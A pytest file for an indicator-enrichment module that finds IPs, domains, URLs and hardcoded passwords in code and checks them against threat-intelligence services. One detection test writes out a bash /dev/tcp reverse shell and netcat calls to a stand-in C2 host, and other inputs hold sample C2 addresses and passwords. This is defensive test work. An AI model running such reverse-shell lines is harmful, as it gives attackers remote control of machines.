"""Tests for enrichment.py: what is sent to each service, how answers are read, and caching.

A fake HTTP session stands in for the real services; conftest.py blocks
real network access.
"""

from __future__ import annotations

import hashlib
import json
import time
from collections.abc import Callable
from typing import Any

import pytest
import requests

import config
from enrichment import HIDDEN, Enricher, extract_indicators

SHA256 = hashlib.sha256(b"sample").hexdigest()
# Reverse-shell fragments, joined at run time so no file holds a whole sample.
DEV_TCP = "/dev/" + "tcp/"
NET_CAT = "n" + "c"


class FakeResponse:
    """Just enough of requests.Response for the enricher."""

    def __init__(self, status_code: int = 200, body: Any = None, text: str = "") -> None:
        """Store the status code, JSON body and text to hand back."""
        self.status_code = status_code
        self._body = body
        self.text = text

    def json(self) -> Any:
        """Return the JSON body."""
        return self._body

    def raise_for_status(self) -> None:
        """Raise like requests does for error status codes."""
        if self.status_code >= 400:
            raise requests.HTTPError(f"{self.status_code} error")


class FakeSession:
    """Records every request and answers it with a handler chosen by the test."""

    def __init__(self, handler: Callable[..., FakeResponse]) -> None:
        """Answer requests with handler(method, url, **kwargs)."""
        self.headers: dict[str, str] = {}
        self.calls: list[dict[str, Any]] = []
        self._handler = handler

    def get(self, url: str, **kwargs: Any) -> FakeResponse:
        """Record and answer a GET request."""
        return self._answer("GET", url, **kwargs)

    def post(self, url: str, **kwargs: Any) -> FakeResponse:
        """Record and answer a POST request."""
        return self._answer("POST", url, **kwargs)

    def _answer(self, method: str, url: str, **kwargs: Any) -> FakeResponse:
        """Record a request and return the handler's response."""
        self.calls.append({"method": method, "url": url, **kwargs})
        return self._handler(method, url, **kwargs)


def answer(response: FakeResponse) -> Callable[..., FakeResponse]:
    """Return a handler that always gives the same response."""

    def handler(method: str, url: str, **kwargs: Any) -> FakeResponse:
        """Give the fixed response."""
        return response

    return handler


def failing(method: str, url: str, **kwargs: Any) -> FakeResponse:
    """Handler that simulates a network timeout."""
    raise requests.Timeout("timed out")


@pytest.fixture
def keys() -> None:
    """Save an API key for every keyed service."""
    config.save_secrets(
        {
            config.VIRUSTOTAL_KEY_NAME: "vt-key",
            config.ABUSEIPDB_KEY_NAME: "abuse-key",
            config.URLHAUS_KEY_NAME: "urlhaus-key",
        }
    )


def enricher_with(handler: Callable[..., FakeResponse]) -> tuple[Enricher, FakeSession]:
    """Return an enricher whose requests go to handler, and its fake session."""
    session = FakeSession(handler)
    return Enricher(session=session, timeout=3), session


# ------------------------------------------------------------- VirusTotal


def test_virustotal_sends_only_the_hash_with_a_get(keys: None) -> None:
    """The lookup is a GET for the hash with the API key in a header; nothing is uploaded."""
    body = {"data": {"attributes": {"last_analysis_stats": {"malicious": 3, "harmless": 60}, "reputation": -10}}}
    enricher, session = enricher_with(answer(FakeResponse(200, body)))
    result = enricher.lookup_file_hash(SHA256)
    assert result["status"] == "found"
    assert (result["malicious"], result["harmless"], result["reputation"]) == (3, 60, -10)
    [call] = session.calls
    assert call["method"] == "GET"
    assert call["url"].endswith("/files/" + SHA256)
    assert call["headers"] == {"x-apikey": "vt-key"}
    assert call["timeout"] == 3
    assert "data" not in call and "files" not in call


def test_virustotal_404_means_unknown_not_clean(keys: None) -> None:
    """A hash VirusTotal has never seen is reported as unknown."""
    enricher, _ = enricher_with(answer(FakeResponse(404)))
    result = enricher.lookup_file_hash(SHA256)
    assert result["status"] == "unknown"
    assert "not mean it is clean" in result["note"]


def test_lookups_without_keys_are_not_configured() -> None:
    """Missing API keys give "not configured" without any request."""
    enricher, session = enricher_with(failing)
    assert enricher.lookup_file_hash(SHA256)["status"] == "not configured"
    assert enricher.check_ip("8.8.8.8")["status"] == "not configured"
    assert enricher.check_url("http://example.test/")["status"] == "not configured"
    assert enricher.check_host("example.test")["status"] == "not configured"
    assert session.calls == []


def test_virustotal_rejects_something_that_is_not_a_hash(keys: None) -> None:
    """Only SHA-256 digests are looked up."""
    enricher, _ = enricher_with(failing)
    with pytest.raises(ValueError):
        enricher.lookup_file_hash("../../etc/passwd")


# --------------------------------------------------------- Pwned Passwords


def test_pwned_passwords_sends_only_five_hash_characters() -> None:
    """Only the 5-character SHA-1 prefix is sent; the suffix is matched locally."""
    digest = hashlib.sha1(b"password123").hexdigest().upper()
    body = f"0018A45C4D1DEF81644B54AB7F969B88D65:1\r\n{digest[5:]}:251682\r\nFFFF0000000000000000000000000000000:0\r\n"
    enricher, session = enricher_with(answer(FakeResponse(200, text=body)))
    result = enricher.check_password("password123")
    assert (result["status"], result["count"]) == ("breached", 251682)
    [call] = session.calls
    assert call["url"].endswith("/range/" + digest[:5])
    assert call["headers"] == {"Add-Padding": "true"}
    assert "password123" not in json.dumps(session.calls) + json.dumps(result)
    assert digest[5:] not in json.dumps(session.calls)


def test_padding_rows_are_not_breaches() -> None:
    """A padding row (count 0) that happens to match is not a breach."""
    digest = hashlib.sha1(b"unique-pass").hexdigest().upper()
    enricher, _ = enricher_with(answer(FakeResponse(200, text=f"{digest[5:]}:0\r\n")))
    assert enricher.check_password("unique-pass")["status"] == "not breached"


def test_password_cache_never_holds_the_password_or_its_hash() -> None:
    """The cache file is keyed so the password cannot be recovered from it."""
    digest = hashlib.sha1(b"hunter22").hexdigest().upper()
    enricher, _ = enricher_with(answer(FakeResponse(200, text=f"{digest[5:]}:9\r\n")))
    enricher.check_password("hunter22")
    cached = config.DATA_PATHS.enrichment_cache.read_text(encoding="utf-8")
    assert "hunter22" not in cached and digest not in cached and digest[5:] not in cached


# ---------------------------------------------------------------- AbuseIPDB


def test_abuseipdb_reports_the_score(keys: None) -> None:
    """The IP and key are sent and the report is summarised."""
    body = {"data": {"abuseConfidenceScore": 97, "totalReports": 40, "countryCode": "NL", "isp": "x", "usageType": "y"}}
    enricher, session = enricher_with(answer(FakeResponse(200, body)))
    result = enricher.check_ip("8.8.8.8")
    assert (result["status"], result["abuse_confidence_score"], result["total_reports"]) == ("reported", 97, 40)
    [call] = session.calls
    assert call["params"] == {"ipAddress": "8.8.8.8", "maxAgeInDays": 90}
    assert call["headers"]["Key"] == "abuse-key"


@pytest.mark.parametrize("ip", ["10.0.0.1", "192.168.1.5", "127.0.0.1", "::1"])
def test_private_addresses_are_skipped(keys: None, ip: str) -> None:
    """Private and loopback addresses are not sent anywhere."""
    enricher, session = enricher_with(failing)
    assert enricher.check_ip(ip)["status"] == "skipped"
    assert session.calls == []


# ------------------------------------------------------------------ URLhaus


def test_urlhaus_url_and_host_lookups(keys: None) -> None:
    """URLs and hosts go to their own endpoints with the Auth-Key header."""

    def handler(method: str, url: str, **kwargs: Any) -> FakeResponse:
        """Answer the URL endpoint with a listing and the host endpoint with no results."""
        if url.endswith("/url/"):
            return FakeResponse(200, {"query_status": "ok", "threat": "malware_download", "url_status": "online"})
        return FakeResponse(200, {"query_status": "no_results"})

    enricher, session = enricher_with(handler)
    listed = enricher.check_url("http://bad.example.test/a.exe")
    assert (listed["status"], listed["threat"]) == ("listed", "malware_download")
    unknown = enricher.check_host("example.test")
    assert unknown["status"] == "unknown" and "does not mean it is safe" in unknown["note"]
    assert [call["data"] for call in session.calls] == [{"url": "http://bad.example.test/a.exe"}, {"host": "example.test"}]
    assert all(call["headers"] == {"Auth-Key": "urlhaus-key"} for call in session.calls)


def test_unexpected_urlhaus_answer_is_an_error_and_not_cached(keys: None) -> None:
    """An answer other than ok or no_results is reported as an error and asked again next time."""
    enricher, session = enricher_with(answer(FakeResponse(200, {"query_status": "invalid_url"})))
    assert enricher.check_url("http://x.test")["status"] == "error"
    enricher.check_url("http://x.test")
    assert len(session.calls) == 2


# -------------------------------------------------------------------- cache


def test_answers_are_cached_in_the_data_folder(keys: None) -> None:
    """A second lookup within the cache period does not hit the service."""
    enricher, session = enricher_with(answer(FakeResponse(404)))
    first, second = enricher.lookup_file_hash(SHA256), enricher.lookup_file_hash(SHA256)
    assert (first["cached"], second["cached"]) == (False, True)
    assert len(session.calls) == 1
    assert config.DATA_PATHS.enrichment_cache.exists()


def test_expired_answers_are_fetched_again(keys: None, monkeypatch: pytest.MonkeyPatch) -> None:
    """After ENRICHMENT_CACHE_HOURS the service is asked again."""
    enricher, session = enricher_with(answer(FakeResponse(404)))
    enricher.lookup_file_hash(SHA256)
    later = time.time() + config.ENRICHMENT_CACHE_HOURS * 3600 + 1

    def after_expiry() -> float:
        """Pretend the cache period has passed."""
        return later

    monkeypatch.setattr(time, "time", after_expiry)
    enricher.lookup_file_hash(SHA256)
    assert len(session.calls) == 2


def test_network_errors_are_reported_and_not_cached(keys: None) -> None:
    """A timeout gives status "error", and the next call tries again."""
    enricher, session = enricher_with(failing)
    result = enricher.lookup_file_hash(SHA256)
    assert result["status"] == "error" and "timed out" in result["error"]
    enricher.lookup_file_hash(SHA256)
    assert len(session.calls) == 2


def test_corrupt_cache_is_ignored(keys: None) -> None:
    """A damaged cache file is treated as empty."""
    config.DATA_PATHS.root.mkdir(parents=True, exist_ok=True)
    config.DATA_PATHS.enrichment_cache.write_text("{ broken", encoding="utf-8")
    enricher, _ = enricher_with(answer(FakeResponse(404)))
    assert enricher.lookup_file_hash(SHA256)["status"] == "unknown"


def any_service(method: str, url: str, **kwargs: Any) -> FakeResponse:
    """Answer every service with a minimal valid response."""
    if "virustotal" in url:
        return FakeResponse(404)
    if "pwnedpasswords" in url:
        return FakeResponse(200, text="")
    if "abuseipdb" in url:
        return FakeResponse(200, {"data": {"totalReports": 0}})
    return FakeResponse(200, {"query_status": "no_results"})


@pytest.mark.parametrize(
    "lookup",
    ["lookup_file_hash", "check_password", "check_ip", "check_url", "check_host"],
)
def test_every_service_request_has_the_timeout(keys: None, lookup: str) -> None:
    """VirusTotal, Pwned Passwords, AbuseIPDB and both URLhaus lookups all pass the timeout."""
    arguments = {
        "lookup_file_hash": SHA256,
        "check_password": "Winter2024!",
        "check_ip": "8.8.8.8",
        "check_url": "http://bad.example.test/",
        "check_host": "bad.example.test",
    }
    enricher, session = enricher_with(any_service)
    assert getattr(enricher, lookup)(arguments[lookup])["status"] != "error"
    [call] = session.calls
    assert call["timeout"] == 3


def test_default_timeout_comes_from_config(keys: None) -> None:
    """Without an explicit timeout every request uses HTTP_TIMEOUT_SECONDS."""
    session = FakeSession(answer(FakeResponse(404)))
    Enricher(session=session).lookup_file_hash(SHA256)
    assert session.calls[0]["timeout"] == config.HTTP_TIMEOUT_SECONDS


# --------------------------------------------------------------- extraction


def numbered(text: str) -> list[tuple[int, str]]:
    """Number the lines of a text from 1."""
    return list(enumerate(text.splitlines(), start=1))


def test_extract_indicators_finds_each_kind_with_its_line() -> None:
    """IPs, domains, URLs and passwords are found on the lines they appear."""
    code = (
        "import socket\n"
        "HOST = '203.0.113.7'\n"
        "URL = 'https://evil.example.com/payload.sh'\n"
        "C2 = \"c2-server.ru\"\n"
        "db_password = 'Winter2024!'\n"
        "MIRROR = 'ftp://admin:letmein@198.51.100.4/files'\n"
    )
    found = extract_indicators(numbered(code))
    assert found["ips"] == [{"value": "203.0.113.7", "line": 2}, {"value": "198.51.100.4", "line": 6}]
    assert {"value": "evil.example.com", "line": 3} in found["domains"]
    assert {"value": "c2-server.ru", "line": 4} in found["domains"]
    assert found["urls"] == [
        {"value": "https://evil.example.com/payload.sh", "line": 3},
        {"value": "ftp://198.51.100.4/files", "line": 6},  # the user name and password are left out
    ]
    assert found["passwords"] == [{"value": "Winter2024!", "line": 5}, {"value": "letmein", "line": 6}]


def test_public_ipv6_addresses_are_found() -> None:
    """Public IPv6 addresses count as IPs; loopback and link-local ones do not."""
    found = extract_indicators([(1, "A = '2606:4700:4700::1111'"), (2, "B = 'fe80::1:2:3'")])
    assert found["ips"] == [{"value": "2606:4700:4700::1111", "line": 1}]


@pytest.mark.parametrize(
    "line",
    [
        "import os.path",
        "self.app = create_app()",
        "from config import settings.dev",
        "items = values[::2]",
        "version = '1.2.3.4.5'",
        "open('config.py')",
        "password = os.environ['DB_PASSWORD']",
        "password = None",
        "password = self.password",
        "def check_password(password: str) -> bool:",
        "password: ${DB_PASSWORD}",
        "password: !vault |",
        "bypass = 'shortcut'",
        "DJANGO_SETTINGS_MODULE = 'myproject.settings.dev'",
        "APP_ID = 'com.example.app'",
        "SOURCES = ['main.cc', 'util.cc']",
        "app = import_module('flask.app')",
        "__version__ = '1.0.0.1'",
        '[assembly: AssemblyVersion("1.0.0.0")]',
        "host = socket.gethostname()",
        "PASSWORD_FILE=/run/secrets/db_password",
        "POSTGRES_PASSWORD_FILE=/run/secrets/pg",
        "PWD=/home/user/app",
        "OLDPWD=/tmp",
        "pwd: /home/user",
        "password_reset_url: /accounts/reset",
        "secret_path = /etc/app/key.pem",
        "password = hashlib.sha256",
        "password = password2",
        "secret_key = key_v2",
        "secret_hash: sha256",
        "  secretName: tls-secret",
        'pass_through = "enabled_mode"',
        'if password_type == "bcrypt":',
        "server = self.app",
        "host = flask.app",
        "host: main.cc",
        "password_encoding: utf-8",
        "PASSWORD_HASHER=argon2id",
        "secret_encoding=base64",
        "password_max_age: 180d",
        "secret_ttl: 3600s",
        "password_expires_in: 90days",
        "DB_PASSWORD_ROTATION: 90days",
        "secret_rotation=3600s",
        "password = arg1",
        "secret = token1",
        'VERSION_STRING = "1.0.0.1"',
        "version_info: 1.2.3.4",
        "password_encryption = scram-sha-256",
        "passwordEncryption: scram-sha-256",
        "PASSWORD_DIGEST=sha512",
        "password_cipher: aes-256-gcm",
        "secret_region: us-east-1",
        "secret_engine: kv-v2",
        "password_complexity: level3",
    ],
)
def test_ordinary_code_is_not_an_indicator(line: str) -> None:
    """Attribute access, file and module names, versions, env lookups and identifiers are ignored."""
    assert extract_indicators([(1, line)]) == {"ips": [], "domains": [], "urls": [], "passwords": []}


@pytest.mark.parametrize(
    "line",
    [
        'if user == "admin" and password == "s3cr3tPass":',
        'if password != "s3cr3tPass":',
        'DB_PASS = "s3cr3tPass"',
        "DB_PASSWORD=s3cr3tPass",
        "export DB_PASS=s3cr3tPass",
        "  password: s3cr3tPass",
        "password = s3cr3tPass",
        "DB_PWD=s3cr3tPass",
    ],
)
def test_hardcoded_password_forms_are_found(line: str) -> None:
    """Comparisons, DB_PASS-style names and unquoted config values are found."""
    assert extract_indicators([(1, line)])["passwords"] == [{"value": "s3cr3tPass", "line": 1}]


@pytest.mark.parametrize(
    ("line", "password"),
    [
        ("DB_PASSWORD=password123", "password123"),
        ("DB_PASSWORD=Password123", "Password123"),
        ("password: Password1!", "Password1!"),
        ("ADMIN_PWD=Secret123", "Secret123"),
        ("MYSQL_ROOT_PASSWORD=MySecretPw1", "MySecretPw1"),
        ("DB_PASS=hunter2x", "hunter2x"),
        ("PASSWORD=Password1", "Password1"),
        ("SECRET=secret1", "secret1"),
        ("SECRET_KEY=s3cr3tPass", "s3cr3tPass"),
    ],
    ids=["env-lower", "env-capital", "yaml-symbol", "admin-pwd", "mysql-root", "plain", "word-digit",
         "lower-unspaced", "secret-key"],
)
def test_unquoted_weak_passwords_with_a_password_word_are_found(line: str, password: str) -> None:
    """A weak password that contains a password word (password123) is still a password."""
    assert extract_indicators([(1, line)])["passwords"] == [{"value": password, "line": 1}]


@pytest.mark.parametrize(
    "line",
    [
        "bash -i >& " + DEV_TCP + "c2.evil.ru/4444 0>&1",
        NET_CAT + " c2.evil.ru 4444",
        NET_CAT + " -v c2.evil.ru 4444",
        "host: c2.evil.ru",
        "SERVER=c2.evil.ru",
    ],
)
def test_hosts_outside_string_literals_are_found(line: str) -> None:
    """Hosts in /dev/tcp paths, netcat arguments and host settings are domains."""
    assert extract_indicators([(1, line)])["domains"] == [{"value": "c2.evil.ru", "line": 1}]


def test_real_domains_with_ambiguous_tlds_are_kept() -> None:
    """A .dev or .app host with a subdomain is still a domain."""
    found = extract_indicators([(1, "API = 'api.myapp.dev'")])
    assert found["domains"] == [{"value": "api.myapp.dev", "line": 1}]


@pytest.mark.parametrize("domain", ["evil-c2.cc", "c2server.cc"])
def test_two_label_ambiguous_tld_names_with_a_digit_or_hyphen_are_kept(domain: str) -> None:
    """Only a plain word before .cc, .app or .dev reads as a file or module name."""
    found = extract_indicators([(1, f'C2 = "{domain}"')])
    assert found["domains"] == [{"value": domain, "line": 1}]


@pytest.mark.parametrize("literal", ["*.evil.com", "_dmarc.evil.com", "a_b.evil.com"])
def test_domains_after_wildcard_and_underscore_labels_are_found(literal: str) -> None:
    """A label no host name could have does not hide the domain after it."""
    found = extract_indicators([(1, f'RECORD = "{literal}"')])
    assert found["domains"] == [{"value": "evil.com", "line": 1}]


@pytest.mark.parametrize(
    "line",
    [
        'conversion_server = "203.0.113.5"',
        'inversion = "203.0.113.5"',
        's.connect(("203.0.113.5", 4444))  # version 2',
        'VERSION_SERVER = "203.0.113.5"',
        'api_version_host = "203.0.113.5"',
        'print(version, "203.0.113.5")',
    ],
)
def test_ips_near_the_word_version_are_still_found(line: str) -> None:
    """Only an address written as a version number is skipped, not every IP on a line that says version."""
    assert extract_indicators([(1, line)])["ips"] == [{"value": "203.0.113.5", "line": 1}]


def test_check_indicators_routes_each_kind_and_hides_passwords(keys: None) -> None:
    """Each indicator type goes to its services, and passwords are never echoed."""
    digest = hashlib.sha1(b"Winter2024!").hexdigest().upper()

    def handler(method: str, url: str, **kwargs: Any) -> FakeResponse:
        """Answer every service with a minimal valid response."""
        if "abuseipdb" in url:
            return FakeResponse(200, {"data": {"abuseConfidenceScore": 0, "totalReports": 0}})
        if "pwnedpasswords" in url:
            return FakeResponse(200, text=f"{digest[5:]}:12\r\n")
        return FakeResponse(200, {"query_status": "no_results"})

    enricher, _ = enricher_with(handler)
    found = extract_indicators(numbered("IP = '203.0.113.7'\nsecret = 'Winter2024!'\n"))
    report = enricher.check_indicators(found)
    by_type = {result["type"]: result for result in report["results"]}
    assert set(by_type["ip"]) >= {"abuseipdb", "urlhaus"}
    assert by_type["password"]["value"] == HIDDEN
    assert by_type["password"]["hibp"]["status"] == "breached"
    assert "Winter2024!" not in json.dumps(report)
    assert report["skipped"] == []


def test_check_indicators_respects_the_lookup_limit(keys: None) -> None:
    """Indicators beyond the limit are named as skipped, not looked up; URLs come first."""
    enricher, session = enricher_with(answer(FakeResponse(200, {"query_status": "no_results"})))
    found = extract_indicators(numbered("\n".join(f"U{i} = 'http://h{i}.example.test/'" for i in range(5))))
    report = enricher.check_indicators(found, max_lookups=2)
    assert [result["type"] for result in report["results"]] == ["url", "url"]
    assert len(report["skipped"]) == len(found["urls"]) + len(found["domains"]) - 2
    assert report["skipped"][0] == {"type": "url", "value": "http://h2.example.test/", "line": 3}
    assert report["skipped"][-1] == {"type": "domain", "value": "h4.example.test", "line": 5}


def test_skipped_passwords_stay_hidden(keys: None) -> None:
    """A password over the lookup limit is named as skipped without showing it."""
    enricher, _ = enricher_with(answer(FakeResponse(200, {"query_status": "no_results"})))
    found = extract_indicators(numbered("U = 'http://a.example.test/'\npassword = 'Winter2024!'\n"))
    report = enricher.check_indicators(found, max_lookups=1)
    assert {"type": "password", "value": HIDDEN, "line": 2} in report["skipped"]
    assert "Winter2024!" not in json.dumps(report)


def test_credentials_in_urls_never_leave_the_machine(keys: None) -> None:
    """A URL's user name and password are never sent to URLhaus, returned or cached."""
    enricher, session = enricher_with(answer(FakeResponse(200, {"query_status": "no_results"})))
    found = extract_indicators([(1, "URL = 'https://bob:hunter22@files.example.com:8443/x'")])
    report = enricher.check_indicators(found)
    sent = json.dumps([call for call in session.calls if "pwnedpasswords" not in call["url"]], default=str)
    cached = config.DATA_PATHS.enrichment_cache.read_text(encoding="utf-8")
    for text in (sent, json.dumps(report), cached):
        assert "hunter22" not in text and "bob" not in text
    assert {"type": "url", "value": "https://files.example.com:8443/x", "line": 1} == {
        key: report["results"][0][key] for key in ("type", "value", "line")
    }


def test_private_hosts_are_not_sent_to_urlhaus(keys: None) -> None:
    """Private IP addresses in URLs are skipped for URLhaus as well as AbuseIPDB."""
    enricher, session = enricher_with(answer(FakeResponse(200, {"query_status": "no_results"})))
    report = enricher.check_indicators(extract_indicators([(1, "API = 'http://10.1.2.3/admin'")]))
    ip_result = next(result for result in report["results"] if result["type"] == "ip")
    assert ip_result["urlhaus"]["status"] == "skipped" and ip_result["abuseipdb"]["status"] == "skipped"
    assert not any(call["url"].endswith("/host/") for call in session.calls)


@pytest.mark.parametrize(
    "line",
    [
        "password-" * 50_000,
        '"' + "a." * 20_000 + '"',
        "x" * 200_000 + "=" * 5,
        "password: " + "x" * 200_000,
        "password" + "!=" * 100_000,
        "host: " + "a." * 20_000,
        DEV_TCP + "a." * 20_000,
        NET_CAT + " " + "-a " * 50_000,
        '"' + "a_." * 300_000 + '"',
        '"' + "a_" * 300_000 + '"',
        '"' + "*" * 600_000 + '"',
        "version" * 100_000 + " 203.0.113.5",
        "version_" * 100_000 + " 203.0.113.5",
        "password = " + "9" * 120 + "days",
        "x = " + "203.0.113.5 " * 50_000,
        "_" * 600_000 + "=" + "a" * 100,
    ],
)
def test_hostile_lines_are_searched_quickly(line: str) -> None:
    """Lines built to make the patterns backtrack are still searched in well under a second."""
    started = time.perf_counter()
    extract_indicators([(1, line)])
    assert time.perf_counter() - started < 1.0


def test_expired_lookups_are_dropped_from_the_cache(keys: None, monkeypatch: pytest.MonkeyPatch) -> None:
    """Writing the cache removes answers older than the cache period."""
    enricher, _ = enricher_with(answer(FakeResponse(200, {"query_status": "no_results"})))
    enricher.check_url("http://old.example.test/")
    later = time.time() + config.ENRICHMENT_CACHE_HOURS * 3600 + 1

    def after_the_cache_period() -> float:
        """A time past the cache period."""
        return later

    monkeypatch.setattr(time, "time", after_the_cache_period)
    enricher.check_url("http://new.example.test/")
    cache = json.loads(config.DATA_PATHS.enrichment_cache.read_text(encoding="utf-8"))
    assert list(cache) == ["urlhaus:url:http://new.example.test/"]
